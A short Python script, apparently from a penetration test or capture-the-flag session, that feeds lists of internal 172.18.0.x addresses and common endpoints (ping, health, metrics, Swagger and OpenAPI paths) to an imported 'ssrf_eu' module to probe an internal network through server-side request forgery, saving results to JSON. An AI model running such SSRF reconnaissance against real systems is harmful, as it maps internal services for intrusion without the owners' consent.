import sys,json
sys.path.insert(0,'/root/i85414')
import ssrf_eu as S
stage=sys.argv[1]
if stage=="cmp":
    t={}; i=0
    for ip in ["172.18.0.7","172.18.0.8","172.18.0.6","172.18.0.2","172.18.0.4"]:
        for p in ["/api/v1/ping","/ping"]:
            i+=1; t["c%02d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,4)
elif stage=="more45":
    paths=["/api/v1/ping/","/api/v1/ping?x=1","/api/v1/healthz","/api/v1/health","/healthz","/health","/ready","/livez",
           "/docs","/openapi.json","/swagger.json","/.well-known/health","/robots.txt","/metrics","/version",
           "/api/v1/mock","/api/v1/mocks","/api/v1/projects","/api/v1/status/ping","/ping/health"]
    t={}; i=0
    for ip in ["172.18.0.4"]:
        for p in paths:
            i+=1; t["d%02d"%i]="http://%s%s"%(ip,p)
    out=S.run(t,4)
json.dump(out,open("/root/i85414/ssrf_s6_%s.json"%stage,"w"),indent=1); print("SAVED",stage,len(out))
